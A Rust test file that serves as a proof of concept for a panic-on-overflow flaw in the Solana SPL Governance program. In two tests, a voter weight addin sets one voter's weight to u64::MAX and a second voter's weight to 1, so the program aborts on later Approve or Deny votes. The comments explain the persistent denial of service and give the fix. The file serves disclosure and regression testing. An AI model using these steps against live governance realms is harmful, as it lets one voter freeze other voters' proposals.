#![cfg(feature = "test-sbf")]

mod program_test;

use {
    program_test::{args::PluginSetupArgs, *},
    solana_program_test::tokio,
    spl_governance::state::enums::{VoteThreshold, VoteTipping},
    spl_governance_addin_api::voter_weight::VoterWeightAction,
};

/// PoC: Governance program panics on vote weight overflow
///
/// When a realm uses a voter weight addin, the addin-provided voter weight
/// is accumulated into `ProposalOption.vote_weight` via `checked_add().unwrap()`.
/// If two voters with weights that sum beyond u64::MAX both cast Approve votes,
/// the second vote causes the program to panic (abort), resulting in:
///
/// 1. Denial of Service: The transaction fails with ProgramFailedToComplete.
/// 2. Persistent DoS: Once a vote_weight is near u64::MAX, ALL subsequent
///    Approve votes on that option will consistently fail until the large-weight
///    voter relinquishes their vote (which they can refuse to do).
/// 3. Governance Disruption: Proposals can be effectively frozen by a single
///    voter with a large enough weight from the voter weight addin.
///
/// Root cause: process_cast_vote.rs lines 123-126 use .unwrap() on checked_add
/// instead of returning a proper GovernanceError.
///
/// Fix: Replace `.checked_add(weight).unwrap()` with
///      `.checked_add(weight).ok_or(GovernanceError::ArithmeticOverflow)?`
#[tokio::test]
async fn test_cast_vote_panics_on_vote_weight_overflow() {
    // --- Setup ---
    // Start governance test with voter weight addin enabled
    let mut governance_test = GovernanceProgramTest::start_with_voter_weight_addin().await;

    let realm_cookie = governance_test
        .with_realm_using_addins(PluginSetupArgs::COMMUNITY_VOTER_WEIGHT)
        .await;

    // Create two distinct voters (token owner records)
    let mut voter1_cookie = governance_test
        .with_community_token_owner_record(&realm_cookie)
        .await;

    let mut voter2_cookie = governance_test
        .with_community_token_owner_record(&realm_cookie)
        .await;

    // Give voter1 initial weight so they can create governance & proposal
    governance_test
        .with_voter_weight_addin_record_impl(
            &mut voter1_cookie,
            100,
            None,
            Some(VoterWeightAction::CreateGovernance),
            None,
        )
        .await
        .unwrap();

    // Use Disabled vote tipping so the proposal stays in Voting state
    // after the first vote (otherwise it would tip and complete immediately).
    let mut governance_config = governance_test.get_default_governance_config();
    governance_config.community_vote_tipping = VoteTipping::Disabled;
    governance_config.community_vote_threshold = VoteThreshold::YesVotePercentage(60);

    let mut governance_cookie = governance_test
        .with_governance_using_config(
            &realm_cookie,
            &voter1_cookie,
            &governance_config,
        )
        .await
        .unwrap();

    // Update voter1's weight for proposal creation
    governance_test
        .with_voter_weight_addin_record_impl(
            &mut voter1_cookie,
            100,
            None,
            Some(VoterWeightAction::CreateProposal),
            None,
        )
        .await
        .unwrap();

    let proposal_cookie = governance_test
        .with_signed_off_proposal(&voter1_cookie, &mut governance_cookie)
        .await
        .unwrap();

    // --- Attack ---
    // Set voter1's weight to u64::MAX via the voter weight addin.
    // This is possible with any addin that returns untrusted/misconfigured weights.
    governance_test
        .with_voter_weight_addin_record_impl(
            &mut voter1_cookie,
            u64::MAX,
            None,
            Some(VoterWeightAction::CastVote),
            Some(proposal_cookie.address),
        )
        .await
        .unwrap();

    // First vote: sets ProposalOption.vote_weight = u64::MAX
    // This succeeds because u64::MAX + 0 = u64::MAX (no overflow yet)
    governance_test
        .with_cast_yes_no_vote(&proposal_cookie, &voter1_cookie, YesNoVote::Yes)
        .await
        .unwrap();

    // Verify the vote weight is now u64::MAX
    let proposal_account = governance_test
        .get_proposal_account(&proposal_cookie.address)
        .await;
    assert_eq!(
        proposal_account.options[0].vote_weight,
        u64::MAX,
        "Vote weight should be u64::MAX after first vote"
    );

    // Set voter2's weight to just 1 - even the smallest additional weight
    // will trigger the overflow
    governance_test
        .with_voter_weight_addin_record_impl(
            &mut voter2_cookie,
            1,
            None,
            Some(VoterWeightAction::CastVote),
            Some(proposal_cookie.address),
        )
        .await
        .unwrap();

    // Second vote: attempts u64::MAX + 1 which overflows.
    // checked_add returns None, .unwrap() causes program panic/abort.
    let err = governance_test
        .with_cast_yes_no_vote(&proposal_cookie, &voter2_cookie, YesNoVote::Yes)
        .await
        .err()
        .unwrap();

    // The error should be a program failure (panic/abort), NOT a clean governance error.
    // This is the vulnerability: the program panics instead of returning an error.
    let err_str = format!("{err:?}");
    assert!(
        err_str.contains("ProgramFailedToComplete")
            || err_str.contains("failed to complete")
            || err_str.contains("Program failed")
            || err_str.contains("panicked"),
        "Expected program panic/abort due to .unwrap() on overflow, got: {err_str}"
    );
}

/// Same vulnerability exists for Vote::Deny path.
/// deny_vote_weight accumulation also uses .checked_add(voter_weight).unwrap()
#[tokio::test]
async fn test_deny_vote_panics_on_vote_weight_overflow() {
    let mut governance_test = GovernanceProgramTest::start_with_voter_weight_addin().await;

    let realm_cookie = governance_test
        .with_realm_using_addins(PluginSetupArgs::COMMUNITY_VOTER_WEIGHT)
        .await;

    let mut voter1_cookie = governance_test
        .with_community_token_owner_record(&realm_cookie)
        .await;

    let mut voter2_cookie = governance_test
        .with_community_token_owner_record(&realm_cookie)
        .await;

    governance_test
        .with_voter_weight_addin_record_impl(
            &mut voter1_cookie,
            100,
            None,
            Some(VoterWeightAction::CreateGovernance),
            None,
        )
        .await
        .unwrap();

    let mut governance_config = governance_test.get_default_governance_config();
    governance_config.community_vote_tipping = VoteTipping::Disabled;

    let mut governance_cookie = governance_test
        .with_governance_using_config(
            &realm_cookie,
            &voter1_cookie,
            &governance_config,
        )
        .await
        .unwrap();

    governance_test
        .with_voter_weight_addin_record_impl(
            &mut voter1_cookie,
            100,
            None,
            Some(VoterWeightAction::CreateProposal),
            None,
        )
        .await
        .unwrap();

    let proposal_cookie = governance_test
        .with_signed_off_proposal(&voter1_cookie, &mut governance_cookie)
        .await
        .unwrap();

    // Voter1 casts Deny with weight = u64::MAX
    governance_test
        .with_voter_weight_addin_record_impl(
            &mut voter1_cookie,
            u64::MAX,
            None,
            Some(VoterWeightAction::CastVote),
            Some(proposal_cookie.address),
        )
        .await
        .unwrap();

    governance_test
        .with_cast_yes_no_vote(&proposal_cookie, &voter1_cookie, YesNoVote::No)
        .await
        .unwrap();

    // Voter2 casts Deny with weight = 1 -> overflow on deny_vote_weight
    governance_test
        .with_voter_weight_addin_record_impl(
            &mut voter2_cookie,
            1,
            None,
            Some(VoterWeightAction::CastVote),
            Some(proposal_cookie.address),
        )
        .await
        .unwrap();

    let err = governance_test
        .with_cast_yes_no_vote(&proposal_cookie, &voter2_cookie, YesNoVote::No)
        .await
        .err()
        .unwrap();

    let err_str = format!("{err:?}");
    assert!(
        err_str.contains("ProgramFailedToComplete")
            || err_str.contains("failed to complete")
            || err_str.contains("Program failed")
            || err_str.contains("panicked"),
        "Expected program panic/abort due to .unwrap() on overflow, got: {err_str}"
    );
}
